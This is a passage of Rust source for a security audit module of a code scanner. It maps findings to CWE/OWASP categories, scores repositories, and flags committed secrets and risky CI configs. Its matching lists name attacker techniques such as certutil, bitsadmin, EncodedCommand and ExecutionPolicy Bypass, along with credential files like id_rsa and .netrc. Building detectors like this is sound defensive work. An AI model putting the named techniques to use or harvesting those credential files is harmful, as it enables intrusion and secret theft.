use crate::engine::{baseline_entries, AuditEngine, BaselineEntry, BaselineFile, BaselineIndex};
use crate::lang::discover_files;
use crate::model::{Category, ScanConfig, Severity, TriggeredRule};
use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;
use std::fs;
use std::path::Path;
use std::time::Instant;

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SecurityPostureFinding {
    pub id: String,
    pub cwe: String,
    pub owasp: String,
    pub severity: Severity,
    pub area: String,
    pub title: String,
    pub remediation: String,
    pub file: String,
    pub line: Option<usize>,
    pub evidence: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CweBreakdownEntry {
    pub cwe: String,
    pub owasp: String,
    pub title: String,
    pub severity: Severity,
    pub rule_count: usize,
    pub total_matches: usize,
    pub remediation: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SecurityAuditReport {
    pub target: String,
    pub score: u8,
    pub grade: String,
    pub risk_level: String,
    pub elapsed_ms: u128,
    pub scanned_files: usize,
    pub peak_rss_mb: Option<usize>,
    pub severity_summary: BTreeMap<String, usize>,
    pub owasp_breakdown: BTreeMap<String, usize>,
    pub cwe_breakdown: Vec<CweBreakdownEntry>,
    pub posture_findings: Vec<SecurityPostureFinding>,
    pub code_findings: Vec<TriggeredRule>,
    pub security_suppressions: Vec<TriggeredRule>,
    pub recommendations: Vec<String>,
}

struct CweMeta {
    cwe: &'static str,
    owasp: &'static str,
    title: &'static str,
    remediation: &'static str,
}

fn map_rule_to_cwe(rule: &TriggeredRule) -> CweMeta {
    map_rule_to_cwe_opt(rule).unwrap_or(CweMeta {
        cwe: "CWE-200",
        owasp: "A05:2021-Security Misconfiguration",
        title: "General Security Misconfiguration / Exposure",
        remediation: "Review the flagged pattern and enforce secure defaults.",
    })
}

pub(crate) fn infer_rule_cwe_id(rule: &TriggeredRule) -> Option<&'static str> {
    map_rule_to_cwe_opt(rule).map(|m| m.cwe)
}

fn map_rule_to_cwe_opt(rule: &TriggeredRule) -> Option<CweMeta> {
    let msg = rule.message.to_ascii_lowercase();
    let id = rule.id.as_str();
    let is_sec = rule.category == Category::SecuritySecrets || id.starts_with("SEC-");
    let is_sup = rule.category == Category::SuppressionsAllows || id.starts_with("SUP-");

    if is_sup {
        return Some(CweMeta {
            cwe: "CWE-693",
            owasp: "A05:2021-Security Misconfiguration",
            title: "Security Check Suppression",
            remediation: "Audit every security-scanner or unsafe-code suppression and remove unnecessary bypasses.",
        });
    }

    if !is_sec {
        return None;
    }

    if msg.contains("ssrf") || msg.contains("server-side request forgery") {
        return Some(CweMeta {
            cwe: "CWE-918",
            owasp: "A10:2021-Server-Side Request Forgery (SSRF)",
            title: "Server-Side Request Forgery (SSRF)",
            remediation: "Validate target URLs against an explicit allow-list of schemes/hosts and block private/loopback/link-local IP ranges after DNS resolution.",
        });
    }
    if msg.contains("xxe")
        || msg.contains("xml external entity")
        || msg.contains("entity expansion")
        || msg.contains("resolve_entities")
        || msg.contains("libxml_noent")
        || msg.contains("libxml_disable_entity_loader")
        || msg.contains("dtdprocessing.parse")
        || msg.contains("documentbuilderfactory")
        || msg.contains("noent: true")
    {
        return Some(CweMeta {
            cwe: "CWE-611",
            owasp: "A05:2021-Security Misconfiguration",
            title: "XML External Entity (XXE)",
            remediation: "Disable DTD processing, external entities, and entity expansion (e.g. defusedxml, FEATURE_SECURE_PROCESSING, DtdProcessing.Prohibit).",
        });
    }
    if msg.contains("ssti")
        || msg.contains("server-side template injection")
        || msg.contains("render_template_string")
    {
        return Some(CweMeta {
            cwe: "CWE-1336",
            owasp: "A03:2021-Injection",
            title: "Server-Side Template Injection (SSTI)",
            remediation: "Never compile untrusted user input as a template; pass data strictly as template context variables.",
        });
    }
    if msg.contains("open redirect") || msg.contains("unvalidated redirect") {
        return Some(CweMeta {
            cwe: "CWE-601",
            owasp: "A01:2021-Broken Access Control",
            title: "URL Redirection to Untrusted Site (Open Redirect)",
            remediation: "Restrict redirects to relative paths or an explicit allow-list of trusted hosts/origins.",
        });
    }
    if msg.contains("path traversal") || msg.contains("directory traversal") {
        return Some(CweMeta {
            cwe: "CWE-22",
            owasp: "A01:2021-Broken Access Control",
            title: "Path Traversal",
            remediation: "Canonicalize resolved file paths and verify they remain strictly within the intended base directory.",
        });
    }
    if msg.contains("redos")
        || msg.contains("catastrophic backtracking")
        || msg.contains("regular expression denial")
    {
        return Some(CweMeta {
            cwe: "CWE-1333",
            owasp: "A05:2021-Security Misconfiguration",
            title: "Inefficient Regular Expression Complexity (ReDoS)",
            remediation: "Avoid compiling untrusted regex patterns or use a linear-time regex engine (e.g. RE2/Rust regex).",
        });
    }
    if msg.contains("weak prng")
        || msg.contains("math.random")
        || msg.contains("math/rand")
        || msg.contains("seed_from_u64")
        || msg.contains("insecure random")
        || msg.contains("predictable random")
    {
        return Some(CweMeta {
            cwe: "CWE-330",
            owasp: "A02:2021-Cryptographic Failures",
            title: "Use of Insufficiently Random Values",
            remediation: "Use a CSPRNG (crypto.randomBytes, Python secrets, Go crypto/rand, Java SecureRandom, OS RNG) for security-sensitive values.",
        });
    }
    if msg.contains("csrf")
        || msg.contains("cross-site request forgery")
        || msg.contains("samesite")
    {
        return Some(CweMeta {
            cwe: "CWE-352",
            owasp: "A01:2021-Broken Access Control",
            title: "Cross-Site Request Forgery (CSRF)",
            remediation: "Keep CSRF middleware enabled, use anti-CSRF tokens, and set SameSite=Lax or Strict on session cookies.",
        });
    }
    if msg.contains("xss")
        || msg.contains("innerhtml")
        || msg.contains("outerhtml")
        || msg.contains("v-html")
        || msg.contains("dangerouslysetinnerhtml")
        || msg.contains("{@html")
        || msg.contains("javascript:")
    {
        return Some(CweMeta {
            cwe: "CWE-79",
            owasp: "A03:2021-Injection",
            title: "Cross-Site Scripting (XSS)",
            remediation: "Render untrusted content via textContent or framework escaping; sanitize any unavoidable HTML with DOMPurify.",
        });
    }
    if msg.contains("sql injection") || msg.contains("sqli") || msg.contains("sql query") {
        return Some(CweMeta {
            cwe: "CWE-89",
            owasp: "A03:2021-Injection",
            title: "SQL Injection",
            remediation: "Use parameterized queries or typed query builders instead of interpolating strings into SQL statements.",
        });
    }
    if msg.contains("command injection")
        || msg.contains("shell: true")
        || msg.contains("shell=true")
        || msg.contains("os.execute")
        || msg.contains("curl output")
        || msg.contains("executionpolicy bypass")
        || msg.contains("certutil")
        || msg.contains("bitsadmin")
        || msg.contains("child_process")
    {
        return Some(CweMeta {
            cwe: "CWE-78",
            owasp: "A03:2021-Injection",
            title: "OS Command Injection",
            remediation: "Pass command arguments as explicit arrays without invoking a shell (shell: false / execFile).",
        });
    }
    if msg.contains("code injection")
        || msg.contains("eval()")
        || msg.contains("new function(")
        || msg.contains("invoke-expression")
        || msg.contains("iex alias")
        || msg.contains("encodedcommand")
        || msg.contains("-enc ")
    {
        return Some(CweMeta {
            cwe: "CWE-94",
            owasp: "A03:2021-Injection",
            title: "Code Injection",
            remediation: "Eliminate eval(), new Function(), and dynamic Invoke-Expression; replace with safe parsers or allow-listed dispatch tables.",
        });
    }
    if msg.contains("deserialization")
        || msg.contains("pickle")
        || msg.contains("yaml.load")
        || msg.contains("binaryformatter")
        || msg.contains("objectinputstream")
        || msg.contains("unserialize")
        || msg.contains("marshal.load")
    {
        return Some(CweMeta {
            cwe: "CWE-502",
            owasp: "A08:2021-Software and Data Integrity Failures",
            title: "Insecure Deserialization",
            remediation: "Use safe data-only formats (JSON, YAML SafeLoader, serde) and never deserialize untrusted binary object graphs.",
        });
    }
    if msg.contains("__proto__") || msg.contains("prototype pollution") {
        return Some(CweMeta {
            cwe: "CWE-1321",
            owasp: "A03:2021-Injection",
            title: "Prototype Pollution",
            remediation: "Use Object.create(null) or Map for dynamic keys and reject '__proto__', 'constructor', and 'prototype'.",
        });
    }
    if msg.contains("tls")
        || msg.contains("certificate")
        || msg.contains("verify=false")
        || msg.contains("rejectunauthorized")
        || msg.contains("strictssl")
        || msg.contains("sslverify")
        || msg.contains("insecureskipverify")
        || msg.contains("danger_accept_invalid_certs")
        || msg.contains("skipcertificatecheck")
        || msg.contains("app transport security")
        || msg.contains("nsallowsarbitraryloads")
    {
        return Some(CweMeta {
            cwe: "CWE-295",
            owasp: "A07:2021-Identification and Authentication Failures",
            title: "Improper Certificate Validation",
            remediation: "Enable strict TLS certificate verification and pin or trust only validated CA bundles.",
        });
    }
    if msg.contains("electron")
        || msg.contains("sandbox")
        || msg.contains("nodeintegration")
        || msg.contains("contextisolation")
        || msg.contains("websecurity")
        || msg.contains("renderer isolation")
    {
        return Some(CweMeta {
            cwe: "CWE-269",
            owasp: "A05:2021-Security Misconfiguration",
            title: "Weakened Renderer Isolation / Sandbox",
            remediation: "Enable contextIsolation: true, sandbox: true, webSecurity: true, and nodeIntegration: false on all Electron BrowserWindows.",
        });
    }
    if msg.contains("hardcoded")
        || msg.contains("embedded pem private key")
        || msg.contains("embedded pgp private key")
        || msg.contains("embedded url credentials")
        || msg.contains("asplaintext")
        || msg.contains("api key")
        || msg.contains("access key")
        || msg.contains("secret key")
        || msg.contains("private key")
        || msg.contains("bearer token")
        || msg.contains("jwt token")
        || msg.contains("password")
        || msg.contains("credential")
        || id == "SEC-CORE-017"
        || id == "SEC-CORE-018"
        || id == "SEC-CORE-019"
        || id == "SEC-CORE-020"
        || id == "SEC-CORE-021"
        || id == "SEC-CORE-022"
        || id == "SEC-CORE-023"
        || id == "SEC-CORE-024"
    {
        return Some(CweMeta {
            cwe: "CWE-798",
            owasp: "A07:2021-Identification and Authentication Failures",
            title: "Hardcoded Credentials / Secrets",
            remediation: "Rotate exposed credentials immediately and load secrets from environment variables or a secret manager.",
        });
    }
    if msg.contains("weak cryptographic")
        || msg.contains("weak hash")
        || msg.contains("md5")
        || msg.contains("sha1")
        || msg.contains("sha-1")
        || msg.contains("rc4")
        || msg.contains("ecb")
        || msg.contains("des/3des")
        || msg.contains("broken rc4")
    {
        return Some(CweMeta {
            cwe: "CWE-327",
            owasp: "A02:2021-Cryptographic Failures",
            title: "Weak Cryptographic Algorithm",
            remediation: "Migrate to SHA-256/SHA-3, Argon2id/bcrypt for passwords, and AEAD ciphers (AES-GCM / ChaCha20-Poly1305).",
        });
    }
    if msg.contains("plaintext http") || msg.contains("http://") || msg.contains("ws://") {
        return Some(CweMeta {
            cwe: "CWE-319",
            owasp: "A02:2021-Cryptographic Failures",
            title: "Cleartext Transmission of Sensitive Data",
            remediation: "Enforce HTTPS and WSS for all non-local network connections.",
        });
    }
    if msg.contains("cors")
        || msg.contains("postmessage")
        || msg.contains("access-control-allow-origin")
        || msg.contains("alloworigin")
        || msg.contains("allowanyorigin")
        || msg.contains("allowedorigins")
        || msg.contains("trustedorigins")
        || msg.contains("cross-origin")
        || msg.contains("checkorigin")
    {
        return Some(CweMeta {
            cwe: "CWE-942",
            owasp: "A05:2021-Security Misconfiguration",
            title: "Permissive Cross-Origin Policy",
            remediation:
                "Replace wildcard '*' origins with an explicit allow-list of trusted origins.",
        });
    }
    if msg.contains("chmod 777")
        || msg.contains("world-writable")
        || msg.contains("user root")
        || msg.contains("uid 0")
        || msg.contains("0.0.0.0/0")
        || msg.contains("::/0")
        || msg.contains("least privilege")
        || msg.contains("overly permissive")
    {
        return Some(CweMeta {
            cwe: "CWE-732",
            owasp: "A05:2021-Security Misconfiguration",
            title: "Overly Permissive Permissions / Privileges",
            remediation: "Apply least privilege: drop root in containers, avoid 777 permissions, and restrict network bindings.",
        });
    }
    if msg.contains("buffer copy")
        || msg.contains("strcpy")
        || msg.contains("delegatecall")
        || msg.contains("selfdestruct")
    {
        return Some(CweMeta {
            cwe: "CWE-119",
            owasp: "A04:2021-Insecure Design",
            title: "Memory / Low-Level Execution Safety Hazard",
            remediation:
                "Use bounds-checked APIs and eliminate unsafe low-level execution primitives.",
        });
    }

    None
}

pub fn run_security_audit(
    engine: &AuditEngine,
    root: &Path,
    config: &ScanConfig,
) -> SecurityAuditReport {
    let start = Instant::now();
    let full_report = engine.scan_directory(root, config);
    let files = discover_files(root, config.use_git_ls_files, &config.exclude_patterns);

    let posture_findings = run_posture_checks(root, &files);

    let code_findings: Vec<TriggeredRule> = full_report
        .triggered_rules
        .iter()
        .filter(|r| r.category == Category::SecuritySecrets)
        .cloned()
        .collect();

    let security_suppressions: Vec<TriggeredRule> = full_report
        .triggered_rules
        .iter()
        .filter(|r| r.category == Category::SuppressionsAllows && is_security_suppression(r))
        .cloned()
        .collect();

    assemble_report(AuditParts {
        target: root.display().to_string(),
        elapsed_ms: start.elapsed().as_millis(),
        scanned_files: full_report.meta.scanned_files,
        peak_rss_mb: full_report.meta.peak_rss_mb,
        posture_findings,
        code_findings,
        security_suppressions,
    })
}

fn posture_fingerprint_text(pf: &SecurityPostureFinding) -> String {
    format!("{}\n{}", pf.title, pf.evidence)
}

/// Baseline covering code findings, security suppressions, and posture findings.
pub fn build_security_baseline(report: &SecurityAuditReport) -> BaselineFile {
    let entries = baseline_entries(&report.code_findings)
        .chain(baseline_entries(&report.security_suppressions))
        .chain(
            report
                .posture_findings
                .iter()
                .map(|pf| BaselineEntry::new(&pf.id, &pf.file, &posture_fingerprint_text(pf))),
        )
        .collect();
    BaselineFile {
        version: 1,
        entries,
    }
}

/// Removes baselined findings and recomputes the score and every breakdown from what remains.
/// Returns the number of suppressed findings.
pub fn apply_security_baseline(report: &mut SecurityAuditReport, baseline: &BaselineFile) -> usize {
    let index = BaselineIndex::new(baseline);
    let posture_before = report.posture_findings.len();
    report
        .posture_findings
        .retain(|pf| !index.contains(&pf.id, &pf.file, &posture_fingerprint_text(pf)));
    let removed = posture_before - report.posture_findings.len()
        + index.suppress(&mut report.code_findings)
        + index.suppress(&mut report.security_suppressions);
    if removed > 0 {
        *report = assemble_report(AuditParts {
            target: std::mem::take(&mut report.target),
            elapsed_ms: report.elapsed_ms,
            scanned_files: report.scanned_files,
            peak_rss_mb: report.peak_rss_mb,
            posture_findings: std::mem::take(&mut report.posture_findings),
            code_findings: std::mem::take(&mut report.code_findings),
            security_suppressions: std::mem::take(&mut report.security_suppressions),
        });
    }
    removed
}

struct AuditParts {
    target: String,
    elapsed_ms: u128,
    scanned_files: usize,
    peak_rss_mb: Option<usize>,
    posture_findings: Vec<SecurityPostureFinding>,
    code_findings: Vec<TriggeredRule>,
    security_suppressions: Vec<TriggeredRule>,
}

/// Derives severity, OWASP and CWE breakdowns plus the score from a set of findings.
fn assemble_report(parts: AuditParts) -> SecurityAuditReport {
    let AuditParts {
        target,
        elapsed_ms,
        scanned_files,
        peak_rss_mb,
        posture_findings,
        code_findings,
        security_suppressions,
    } = parts;

    let mut severity_summary: BTreeMap<String, usize> = BTreeMap::new();
    for s in [
        Severity::Critical,
        Severity::High,
        Severity::Medium,
        Severity::Low,
        Severity::Info,
    ] {
        severity_summary.insert(s.as_str().to_string(), 0);
    }

    let mut owasp_breakdown: BTreeMap<String, usize> = BTreeMap::new();
    let mut cwe_map: BTreeMap<&'static str, CweBreakdownEntry> = BTreeMap::new();

    for pf in &posture_findings {
        *severity_summary
            .entry(pf.severity.as_str().to_string())
            .or_insert(0) += 1;
        *owasp_breakdown.entry(pf.owasp.clone()).or_insert(0) += 1;
    }

    for rule in code_findings.iter().chain(security_suppressions.iter()) {
        *severity_summary
            .entry(rule.severity.as_str().to_string())
            .or_insert(0) += rule.count;
        let meta = map_rule_to_cwe(rule);
        *owasp_breakdown.entry(meta.owasp.to_string()).or_insert(0) += rule.count;
        let entry = cwe_map
            .entry(meta.cwe)
            .or_insert_with(|| CweBreakdownEntry {
                cwe: meta.cwe.to_string(),
                owasp: meta.owasp.to_string(),
                title: meta.title.to_string(),
                severity: rule.severity,
                rule_count: 0,
                total_matches: 0,
                remediation: meta.remediation.to_string(),
            });
        if rule.severity < entry.severity {
            entry.severity = rule.severity;
        }
        entry.rule_count += 1;
        entry.total_matches += rule.count;
    }

    // Merge posture CWEs into cwe_breakdown as well.
    let mut cwe_breakdown: Vec<CweBreakdownEntry> = cwe_map.into_values().collect();
    for pf in &posture_findings {
        if let Some(existing) = cwe_breakdown.iter_mut().find(|c| c.cwe == pf.cwe) {
            existing.rule_count += 1;
            existing.total_matches += 1;
            if pf.severity < existing.severity {
                existing.severity = pf.severity;
            }
        } else {
            cwe_breakdown.push(CweBreakdownEntry {
                cwe: pf.cwe.clone(),
                owasp: pf.owasp.clone(),
                title: pf.title.clone(),
                severity: pf.severity,
                rule_count: 1,
                total_matches: 1,
                remediation: pf.remediation.clone(),
            });
        }
    }
    cwe_breakdown.sort_by(|a, b| {
        a.severity
            .cmp(&b.severity)
            .then_with(|| b.total_matches.cmp(&a.total_matches))
    });

    let (score, grade, risk_level) =
        compute_security_score(&posture_findings, &code_findings, &security_suppressions);
    let recommendations =
        build_recommendations(&posture_findings, &cwe_breakdown, &security_suppressions);

    SecurityAuditReport {
        target,
        score,
        grade,
        risk_level,
        elapsed_ms,
        scanned_files,
        peak_rss_mb,
        severity_summary,
        owasp_breakdown,
        cwe_breakdown,
        posture_findings,
        code_findings,
        security_suppressions,
        recommendations,
    }
}

fn is_security_suppression(r: &TriggeredRule) -> bool {
    let m = r.message.to_ascii_lowercase();
    m.contains("nosec")
        || m.contains("nosemgrep")
        || m.contains("nosonar")
        || m.contains("codeql")
        || m.contains("unsafe")
        || m.contains("security")
        || m.contains("checkov")
        || m.contains("tfsec")
        || m.contains("trivy")
        || m.contains("slither")
        || m.contains("sensitive 'auth'")
        || m.contains("sensitive 'token'")
        || m.contains("sensitive 'secret'")
        || m.contains("sensitive 'crypto'")
        || m.contains("sensitive 'sql'")
        || m.contains("sensitive 'eval'")
}

fn compute_security_score(
    posture: &[SecurityPostureFinding],
    code: &[TriggeredRule],
    suppressions: &[TriggeredRule],
) -> (u8, String, String) {
    // Logarithmic diminishing deduction per distinct rule/posture finding so large repos
    // are graded realistically while Critical posture flaws still impact the score sharply.
    let mut penalty: f64 = 0.0;
    for pf in posture {
        penalty += match pf.severity {
            Severity::Critical => 16.0,
            Severity::High => 8.0,
            Severity::Medium => 4.0,
            Severity::Low => 1.5,
            Severity::Info => 0.5,
        };
    }
    for r in code {
        let weight = match r.severity {
            Severity::Critical => 12.0,
            Severity::High => 5.5,
            Severity::Medium => 2.5,
            Severity::Low => 1.0,
            Severity::Info => 0.25,
        };
        let scale = 1.0 + (r.count as f64).ln_1p() * 0.35;
        penalty += (weight * scale).min(weight * 2.5);
    }
    for s in suppressions {
        penalty += 2.0 + (s.count as f64).ln_1p() * 0.5;
    }

    let score = (100.0 - penalty).clamp(0.0, 100.0).round() as u8;
    let (grade, risk) = match score {
        95..=100 => ("A+", "Low"),
        85..=94 => ("A", "Low"),
        75..=84 => ("B", "Moderate"),
        60..=74 => ("C", "Elevated"),
        40..=59 => ("D", "High"),
        _ => ("F", "Critical"),
    };
    (score, grade.to_string(), risk.to_string())
}

fn build_recommendations(
    posture: &[SecurityPostureFinding],
    cwes: &[CweBreakdownEntry],
    suppressions: &[TriggeredRule],
) -> Vec<String> {
    let mut recs = Vec::new();
    for pf in posture.iter().filter(|p| p.severity <= Severity::High) {
        let entry = format!("[{}] {}: {}", pf.cwe, pf.title, pf.remediation);
        if !recs.contains(&entry) {
            recs.push(entry);
        }
        if recs.len() >= 5 {
            break;
        }
    }
    for cwe in cwes.iter().take(6) {
        let entry = format!(
            "[{}] {} ({} matches): {}",
            cwe.cwe, cwe.title, cwe.total_matches, cwe.remediation
        );
        if !recs.contains(&entry) {
            recs.push(entry);
        }
    }
    if !suppressions.is_empty() {
        recs.push(format!(
            "[CWE-693] Review {} security-related suppression rule(s) to ensure real vulnerabilities are not masked.",
            suppressions.len()
        ));
    }
    if recs.is_empty() {
        recs.push("No high-risk security findings detected. Keep dependencies pinned and run Anvarea SARIF checks in CI.".to_string());
    }
    recs
}

fn run_posture_checks(root: &Path, files: &[String]) -> Vec<SecurityPostureFinding> {
    let mut findings = Vec::new();
    let has_security_md = files.iter().any(|f| {
        let l = f.replace('\\', "/").to_ascii_lowercase();
        l == "security.md" || l == ".github/security.md" || l == "docs/security.md"
    });
    if !has_security_md && !files.is_empty() {
        findings.push(SecurityPostureFinding {
            id: "POSTURE-010".to_string(),
            cwe: "CWE-693".to_string(),
            owasp: "A05:2021-Security Misconfiguration".to_string(),
            severity: Severity::Low,
            area: "governance".to_string(),
            title: "Missing SECURITY.md vulnerability disclosure policy".to_string(),
            remediation: "Add a SECURITY.md file describing supported versions and private vulnerability reporting channels.".to_string(),
            file: "SECURITY.md".to_string(),
            line: None,
            evidence: "No SECURITY.md found at repository root or .github/".to_string(),
        });
    }

    // Check root .gitignore secret protection when repository has files
    if let Some(gi_rel) = files
        .iter()
        .find(|f| f.replace('\\', "/").eq_ignore_ascii_case(".gitignore"))
    {
        if let Ok(gi_body) = read_bounded_utf8(&root.join(gi_rel)) {
            inspect_gitignore(gi_rel, &gi_body, &mut findings);
        }
    }

    for rel in files {
        let norm_rel = rel.replace('\\', "/");
        let lower = norm_rel.to_ascii_lowercase();
        let base = lower.rsplit('/').next().unwrap_or(&lower);

        // 1. Committed secret / private-key / credential / state files
        let is_env_secret = (base == ".env" || base.starts_with(".env.") || base == ".envrc")
            && !base.contains("example")
            && !base.contains("sample")
            && !base.contains("template")
            && !base.contains("dist")
            && !base.contains("schema");
        let is_pem_or_key = base.ends_with(".pem") || base.ends_with(".key");
        let is_rc_cred = matches!(base, ".npmrc" | ".pypirc" | ".netrc");
        let is_kubeconfig = base == "kubeconfig"
            || base.ends_with(".kubeconfig")
            || lower.ends_with("/.kube/config")
            || lower == ".kube/config";
        let is_tfstate =
            (base.ends_with(".tfstate") || base.contains(".tfstate.")) && !base.contains("example");
        let is_service_account = base.starts_with("service-account") && base.ends_with(".json")
            || base.contains("-service-account") && base.ends_with(".json");
        let is_hard_key_file = base.ends_with(".p12")
            || base.ends_with(".pfx")
            || base.ends_with(".jks")
            || base.ends_with(".keystore")
            || base.ends_with(".p8")
            || matches!(
                base,
                "id_rsa" | "id_ed25519" | "id_ecdsa" | "id_dsa" | "credentials.json"
            );

        if is_env_secret
            || is_pem_or_key
            || is_rc_cred
            || is_kubeconfig
            || is_tfstate
            || is_service_account
            || is_hard_key_file
        {
            let abs = root.join(rel);
            let body = read_bounded_utf8(&abs).ok();

            if is_pem_or_key {
                if let Some(text) = &body {
                    let has_priv_key = text.contains("PRIVATE KEY-----")
                        || text.contains("BEGIN PGP PRIVATE KEY BLOCK");
                    let is_public_cert_bundle = !has_priv_key
                        && (text.contains("BEGIN CERTIFICATE-----")
                            || base.contains("ca-bundle")
                            || base.contains("ca-certificates")
                            || base.contains("cacert")
                            || base.contains("root-ca")
                            || base.contains("roots.pem")
                            || base.contains("ca.pem")
                            || base.contains("fullchain.pem")
                            || base.contains("chain.pem"));
                    if is_public_cert_bundle {
                        findings.push(SecurityPostureFinding {
                            id: "POSTURE-001C".to_string(),
                            cwe: "CWE-295".to_string(),
                            owasp: "A07:2021-Identification and Authentication Failures".to_string(),
                            severity: Severity::Info,
                            area: "secrets-exposure".to_string(),
                            title: "Public CA certificate or bundle tracked (no private key detected)".to_string(),
                            remediation: "Confirm only public certificates are included and no private key material is appended.".to_string(),
                            file: rel.clone(),
                            line: None,
                            evidence: format!("Tracked public certificate file: {rel}"),
                        });
                        continue;
                    }
                }
            }

            if is_rc_cred {
                let has_creds = body
                    .as_deref()
                    .map(|text| rc_file_has_credentials(base, text))
                    .unwrap_or(false);
                if !has_creds {
                    continue;
                }
            }

            if is_env_secret {
                let populated_secret = body
                    .as_deref()
                    .map(env_has_non_empty_secret)
                    .unwrap_or(true);
                let (sev, title) = if populated_secret {
                    (
                        Severity::Critical,
                        "Sensitive .env/.envrc file with secret values tracked in repository",
                    )
                } else {
                    (
                        Severity::Medium,
                        "Tracked .env template file (rename to .env.example to prevent accidental secret commits)",
                    )
                };
                findings.push(SecurityPostureFinding {
                    id: "POSTURE-001".to_string(),
                    cwe: "CWE-798".to_string(),
                    owasp: "A07:2021-Identification and Authentication Failures".to_string(),
                    severity: sev,
                    area: "secrets-exposure".to_string(),
                    title: title.to_string(),
                    remediation: "Remove secret/key files from git, add to .gitignore, and rotate any exposed credentials.".to_string(),
                    file: rel.clone(),
                    line: None,
                    evidence: format!("Tracked sensitive file: {rel}"),
                });
                continue;
            }

            let (sev, title) = if is_tfstate {
                let has_secret_fields = body
                    .as_deref()
                    .map(|t| {
                        let tl = t.to_ascii_lowercase();
                        tl.contains("password")
                            || tl.contains("secret")
                            || tl.contains("private_key")
                            || tl.contains("access_key")
                            || tl.contains("token")
                    })
                    .unwrap_or(true);
                if has_secret_fields {
                    (
                        Severity::Critical,
                        "Terraform state file with potential secrets tracked in repository",
                    )
                } else {
                    (
                        Severity::High,
                        "Terraform state file tracked in repository (use remote encrypted backend)",
                    )
                }
            } else if is_service_account {
                let has_priv = body
                    .as_deref()
                    .map(|t| t.contains("\"private_key\"") || t.contains("\"client_email\""))
                    .unwrap_or(true);
                if has_priv {
                    (
                        Severity::Critical,
                        "Cloud service-account key file tracked in repository",
                    )
                } else {
                    (
                        Severity::Medium,
                        "Service-account JSON file tracked in repository (verify no credentials embedded)",
                    )
                }
            } else {
                (
                    Severity::Critical,
                    "Sensitive secret, credential, or private-key file tracked in repository",
                )
            };

            findings.push(SecurityPostureFinding {
                id: "POSTURE-001".to_string(),
                cwe: "CWE-798".to_string(),
                owasp: "A07:2021-Identification and Authentication Failures".to_string(),
                severity: sev,
                area: "secrets-exposure".to_string(),
                title: title.to_string(),
                remediation: "Remove secret/key/state files from git, add to .gitignore, and rotate any exposed credentials.".to_string(),
                file: rel.clone(),
                line: None,
                evidence: format!("Tracked sensitive file: {rel}"),
            });
            continue;
        }

        // Only read structured security-relevant config/manifest/CI/IaC files for posture inspection
        let is_workflow = lower.starts_with(".github/workflows/")
            && (lower.ends_with(".yml") || lower.ends_with(".yaml"));
        let is_gitlab_ci = base == ".gitlab-ci.yml" || base == ".gitlab-ci.yaml";
        let is_azure_ci = base == "azure-pipelines.yml"
            || base == "azure-pipelines.yaml"
            || base.ends_with(".azure-pipelines.yml")
            || base.ends_with(".azure-pipelines.yaml");
        let is_jenkinsfile = base == "jenkinsfile"
            || base.starts_with("jenkinsfile.")
            || base.ends_with(".jenkinsfile");
        let is_dockerfile = base == "dockerfile" || base.starts_with("dockerfile.");
        let is_compose = base.starts_with("docker-compose")
            && (base.ends_with(".yml") || base.ends_with(".yaml"));
        let is_terraform = base.ends_with(".tf") || base.ends_with(".tfvars");
        let is_yaml = lower.ends_with(".yml") || lower.ends_with(".yaml");
        let is_k8s_path = is_yaml
            && (lower.contains("/k8s/")
                || lower.starts_with("k8s/")
                || lower.contains("/kubernetes/")
                || lower.starts_with("kubernetes/")
                || lower.contains("/charts/")
                || lower.starts_with("charts/")
                || lower.contains("/helm/")
                || lower.starts_with("helm/")
                || lower.contains("/manifests/")
                || lower.starts_with("manifests/")
                || lower.contains("/templates/"));
        let is_android_manifest = base == "androidmanifest.xml";
        let is_info_plist = base == "info.plist";
        let is_pkg_json = base == "package.json";
        let is_requirements = base == "requirements.txt";
        let is_cargo_toml = base == "cargo.toml";

        if !(is_workflow
            || is_gitlab_ci
            || is_azure_ci
            || is_jenkinsfile
            || is_dockerfile
            || is_compose
            || is_terraform
            || is_k8s_path
            || (is_yaml && !is_workflow && !is_compose && !is_gitlab_ci && !is_azure_ci)
            || is_android_manifest
            || is_info_plist
            || is_pkg_json
            || is_requirements
            || is_cargo_toml)
        {
            continue;
        }

        let abs = root.join(rel);
        let Ok(content) = read_bounded_utf8(&abs) else {
            continue;
        };

        if is_workflow {
            inspect_github_workflow(rel, &content, &mut findings);
        } else if is_gitlab_ci {
            inspect_gitlab_ci(rel, &content, &mut findings);
        } else if is_azure_ci {
            inspect_azure_pipelines(rel, &content, &mut findings);
        } else if is_jenkinsfile {
            inspect_jenkinsfile(rel, &content, &mut findings);
        } else if is_dockerfile {
            inspect_dockerfile(rel, &content, &mut findings);
        } else if is_compose {
            inspect_docker_compose(rel, &content, &mut findings);
        } else if is_terraform {
            inspect_terraform(rel, &content, &mut findings);
        } else if is_android_manifest {
            inspect_android_manifest(rel, &content, &mut findings);
        } else if is_info_plist {
            inspect_info_plist(rel, &content, &mut findings);
        } else if is_pkg_json {
            inspect_package_json(rel, &content, &mut findings);
        } else if is_requirements {
            inspect_requirements_txt(rel, &content, &mut findings);
        } else if is_cargo_toml {
            inspect_cargo_toml(rel, &content, &mut findings);
        } else if is_yaml
            && (is_k8s_path || (content.contains("apiVersion:") && content.contains("kind:")))
        {
            inspect_k8s_helm(rel, &content, &mut findings);
        }
    }

    findings.sort_by(|a, b| a.severity.cmp(&b.severity).then_with(|| a.id.cmp(&b.id)));
    findings
}

fn read_bounded_utf8(path: &Path) -> std::io::Result<String> {
    const MAX_POSTURE_FILE_BYTES: u64 = 2 * 1024 * 1024;
    let meta = fs::metadata(path)?;
    if meta.len() > MAX_POSTURE_FILE_BYTES {
        return Err(std::io::Error::new(
            std::io::ErrorKind::InvalidData,
            "file exceeds posture inspection size cap",
        ));
    }
    fs::read_to_string(path)
}

fn strip_yaml_inline_comment(line: &str) -> &str {
    let mut in_single = false;
    let mut in_double = false;
    let bytes = line.as_bytes();
    for (i, &b) in bytes.iter().enumerate() {
        match b {
            b'\'' if !in_double => in_single = !in_single,
            b'"' if !in_single && (i == 0 || bytes[i - 1] != b'\\') => in_double = !in_double,
            b'#' if !in_single && !in_double && (i == 0 || bytes[i - 1].is_ascii_whitespace()) => {
                return line[..i].trim_end();
            }
            _ => {}
        }
    }
    line
}

fn workflow_has_pr_target_trigger(content: &str) -> bool {
    let mut in_on_block = false;
    let mut on_indent = 0usize;
    for line in content.lines() {
